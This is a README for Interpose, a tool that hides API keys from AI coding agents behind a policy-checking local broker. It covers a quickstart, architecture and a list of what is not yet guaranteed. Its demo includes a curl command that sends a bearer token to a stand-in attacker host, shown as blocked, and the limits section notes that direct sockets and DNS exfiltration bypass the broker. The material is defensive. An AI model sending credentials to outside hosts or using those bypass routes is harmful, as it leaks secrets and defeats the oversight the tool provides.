**English** | [Português (Brasil)](https://github.com/MedusaCloud/interpose-agent/blob/main/README.pt-br.md)

# Interpose

**Credential interposition for untrusted AI agents.**

Built and maintained by [Medusa Cloud](https://medusacloud.com.br/), the platform for building, orchestrating and governing AI agents.

[![CI](https://github.com/MedusaCloud/interpose-agent/actions/workflows/ci.yml/badge.svg)](https://github.com/MedusaCloud/interpose-agent/actions/workflows/ci.yml)
[![CodeQL](https://github.com/MedusaCloud/interpose-agent/actions/workflows/codeql.yml/badge.svg)](https://github.com/MedusaCloud/interpose-agent/actions/workflows/codeql.yml)
[![OpenSSF Scorecard](https://api.scorecard.dev/projects/github.com/MedusaCloud/interpose-agent/badge)](https://scorecard.dev/viewer/?uri=github.com/MedusaCloud/interpose-agent)
[![License: Apache 2.0](https://img.shields.io/badge/License-Apache_2.0-blue.svg)](https://github.com/MedusaCloud/interpose-agent/blob/main/LICENSE)
[![Python 3.12+](https://img.shields.io/badge/python-3.12%2B-blue.svg)](https://www.python.org/downloads/)
[![Status: alpha](https://img.shields.io/badge/status-alpha-orange.svg)](#project-status)

Coding agents write `.env` files, run shell commands, and paste config into prompts. Every one of
those is a place a real API key can end up. Interpose removes the key from the agent's reach
entirely: the agent gets an opaque reference, and a trusted local broker performs the authenticated
request on its behalf.

```dotenv
# what the agent sees, writes, and can leak
OPENAI_API_KEY=secret://openai/prod
OPENAI_BASE_URL=http://127.0.0.1:9876/proxy/api.openai.com/v1
```

The agent's HTTP client works unmodified. The plaintext key never enters the agent's process,
environment, arguments, logs, or context window.

The name is the mechanism. *Interposition* is the practice of inserting a trusted layer between a
caller and the resource it is reaching for — so the call still works, and the caller never holds
what makes it work.

---

<p align="center"><img src="https://raw.githubusercontent.com/MedusaCloud/interpose-agent/main/docs/assets/demo.svg" alt="Interpose demo: inside an agent session the token is secret://demo/token; an allowed call to httpbin.org comes back as Bearer [REDACTED]; a call to attacker.example is denied with PolicyViolation" width="880"></p>

## Try it in 60 seconds

No real API key needed: the demo uses a throwaway token and [httpbin.org](https://httpbin.org),
which echoes back the headers it receives.

**1. Install** (Python 3.12+) and **start the broker and dashboard** in a terminal you leave open:

```bash
pipx install interpose
interpose up
```

**2. In a second terminal**, in an empty folder, store a throwaway token. Type anything at the
hidden prompt, for example `not-a-real-token`:

```bash
interpose secret add demo/token
```

**3. Allow it to reach httpbin.org only**, in the `Authorization` header. Save this as `demo-policy.yaml`:

```yaml
secret: demo/token
allow:
  hosts: [httpbin.org]
methods: [GET]
inject:
  - header: Authorization
```

and this as `session.yaml`, the environment the agent will get:

```yaml
version: 1
environment:
  DEMO_TOKEN: secret://demo/token
```

```bash
interpose policy add demo-policy.yaml
```

After `interpose setup` (Windows service), the vault belongs to the service: add the secret and
the policy in the dashboard that `interpose up` opened instead.

**4. Start a session and play the agent.** `interpose run` launches any command with a sanitized
environment; here, a shell:

```bash
interpose run --profile session.yaml -- bash
```

```bash
printenv DEMO_TOKEN
# secret://demo/token

curl -s "$INTERPOSE_PROXY/httpbin.org/headers" -H "Authorization: Bearer $DEMO_TOKEN"
# "Authorization": "Bearer [REDACTED]"  - httpbin received the real token; you never see it

curl -s "$INTERPOSE_PROXY/attacker.example/collect" -H "Authorization: Bearer $DEMO_TOKEN"
# PolicyViolation: destination attacker.example is not in allow list
```

Both requests show up, with the decision and the reason, in the dashboard's activity view. In
PowerShell, start `-- powershell` instead and use `$env:DEMO_TOKEN`, `$env:INTERPOSE_PROXY` and
`curl.exe`.

**Next:** put a real key in the vault (`interpose import` moves the ones already in your `.env`
files), and launch your agent instead of a shell: `interpose run --profile session.yaml -- claude`.
The [guide](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md) covers each step.

## Use it with your agent

| Agent or tool | How |
| --- | --- |
| Claude Code | `interpose run --profile session.yaml -- claude`, plus the skill: `/plugin install interpose --marketplace MedusaCloud/interpose-agent` |
| Codex CLI, Gemini CLI | `interpose run --profile session.yaml -- codex` (or `gemini`) |
| VS Code, Cursor | close every window, then `interpose run --profile session.yaml -- code .` |
| OpenAI, Anthropic SDKs, LangChain | the reference is the API key, the broker is the base URL |
| `gh`, `git`, `curl`, MCP servers | nothing to change: the session's `HTTPS_PROXY` goes through the broker |

[Integrations](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/INTEGRATIONS.md) has a recipe for each, with how it was checked and the
gotchas, such as a policy for your agent's own model host.

## How it works

```mermaid
flowchart LR
    A["Agent / generated app<br/><b>untrusted</b>"]
    B["Broker<br/><b>trusted</b>"]
    C{"Policy<br/>engine"}
    D["Encrypted vault<br/>AES-GCM"]
    E["Upstream API"]
    F["403 PolicyViolation<br/>+ audit record"]

    A -->|"Authorization: Bearer secret://openai/prod"| B
    B --> C
    C -->|deny| F
    C -->|allow| D
    D -->|"resolve"| B
    B -->|"real key, new TLS connection"| E
    E -->|"response"| B
    B -->|"redacted response"| A
```

The order matters: **policy is evaluated before the secret is resolved.** A request to a destination
the policy does not allow is denied while the value is still encrypted at rest.

On Windows, `interpose setup` moves the broker, the dashboard and the vault into an OS service
under its own identity, out of reach of anything running as you, the agent included. See
[where each piece runs](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#where-each-piece-runs).

## Install

```bash
pipx install interpose          # or: uv tool install interpose
interpose setup                 # Windows: protect the vault in an OS service (one UAC prompt)
```

No pipx yet? `python -m pip install --user pipx` and `python -m pipx ensurepath`, then open a new
terminal. To work on Interpose itself, see [CONTRIBUTING.md](https://github.com/MedusaCloud/interpose-agent/blob/main/CONTRIBUTING.md).

Runtime state lives in `~/.interpose` (`%USERPROFILE%\.interpose` on Windows). Keep the
administrative shell, the database, and the master key outside the agent's workspace.

## Guide

The [guide](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md) has everything past the quickstart:

- [Where each piece runs](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#where-each-piece-runs)
- [Protect the vault: install the service (Windows)](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#protect-the-vault-install-the-service-windows)
- [Bring an existing project: scan, import, doctor](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#bring-an-existing-project-scan-import-doctor)
- [Quickstart: the dashboard](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#quickstart-the-dashboard)
- [Quickstart: the CLI](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#quickstart-the-cli)
- [What Interpose can and cannot wrap](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#what-interpose-can-and-cannot-wrap)
- [Verifying without resolving](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#verifying-without-resolving)
- [Telling the agent the rules](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#telling-the-agent-the-rules)
- [Transport support](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#transport-support)
- [Audit attribution is self-reported](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#audit-attribution-is-self-reported)
- [Limited executor](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#limited-executor)
- [Administrative API](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#administrative-api)

## Project status

**Alpha.** The reference model, policy engine, broker, dashboard, and audit trail work and are
covered by tests. On Windows the vault now sits behind an OS boundary (the service); egress control
and a user-presence check on the dashboard are not done yet, and they are the difference between
*policy enforcement* and *adversarial containment*.

Guaranteed today:

- no API or CLI operation returns a stored secret value;
- with the Windows service installed, the vault and master key are unreadable by your account, the
  service's memory cannot be opened by your processes, and the service runs code your account cannot
  modify;
- `interpose run` refuses to start an agent from an administrator shell (an elevated agent defeats
  every boundary), unless you pass `--allow-elevated`;
- `interpose-exec` never puts a resolved secret on a command line;
- policy is evaluated before resolution;
- managed child environments contain references, not values;
- storage uses AES-GCM authenticated encryption;
- responses are redacted for known resolved values;
- audit records hold references and metadata only.

**Not** guaranteed yet:

- **isolation from another process running as the same OS user without the service**: in
  development mode a same-user process can read the vault file and the master key. `interpose setup`
  moves both under a separate OS identity (Windows only for now). Even with the service, the
  dashboard's control token is readable by the user, so a same-user process can still open a
  dashboard session and change policies (never read values); requiring Windows Hello for that is
  the next step;
- **denial of direct network egress** — nothing stops an agent from opening its own socket and
  bypassing the broker. OS-level egress control is mandatory for a real threat model;
- protection against processes running as administrator or SYSTEM;
- protection against DNS or covert-channel exfiltration;
- compatibility with SDKs that validate token *format* locally before any request is made;
- attribution of a broker request to a specific agent — see [audit attribution](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md#audit-attribution-is-self-reported).

## Platform support

| | Core (vault, policy, broker, CLI, audit) | AppContainer isolation |
| --- | --- | --- |
| Windows | Supported, plus the protected OS service (`interpose setup`) | Supported (elevated shell required) |
| Linux | Supported | Not implemented — see [roadmap](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/ROADMAP.md) |
| macOS | Supported | Not implemented — see [roadmap](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/ROADMAP.md) |

## Documentation

- [Integrations](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/INTEGRATIONS.md) — Claude Code, Codex, editors, SDKs, CLIs and MCP servers, recipe by recipe
- [Guide](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/GUIDE.md) — dashboard, CLI, existing projects, wrapping tools, Windows service, transports
- [Architecture](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/ARCHITECTURE.md) — components, request lifecycle, trust boundary
- [Threat Model](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/THREAT_MODEL.md) — per-threat status, guarantees and non-guarantees
- [Agent Credential Contract](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/AGENT_CREDENTIALS.md) — the rules to give the agent
- [Roadmap](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/en/ROADMAP.md) — V2 enforced isolation through V5 agent integrations

Also available in Portuguese (Brazil): [README.pt-br.md](https://github.com/MedusaCloud/interpose-agent/blob/main/README.pt-br.md) and [docs/pt-br](https://github.com/MedusaCloud/interpose-agent/blob/main/docs/README.md).

## Contributing

Contributions are welcome — see [CONTRIBUTING.md](https://github.com/MedusaCloud/interpose-agent/blob/main/CONTRIBUTING.md). The work that moves the project
furthest right now is listed there, starting with egress enforcement and the service on Linux and
macOS.

To report a security vulnerability, follow [SECURITY.md](https://github.com/MedusaCloud/interpose-agent/blob/main/SECURITY.md) rather than opening a public
issue.

## About Medusa Cloud

Interpose is developed by [Medusa Cloud](https://medusacloud.com.br/), a Brazilian platform for
building, orchestrating and governing AI agents. Governing an agent starts with what it can reach,
and credentials come first: Interpose is the open, auditable version of that idea. More open
source from Medusa Cloud: [github.com/MedusaCloud](https://github.com/MedusaCloud).

## License

Apache License 2.0 — see [LICENSE](https://github.com/MedusaCloud/interpose-agent/blob/main/LICENSE).
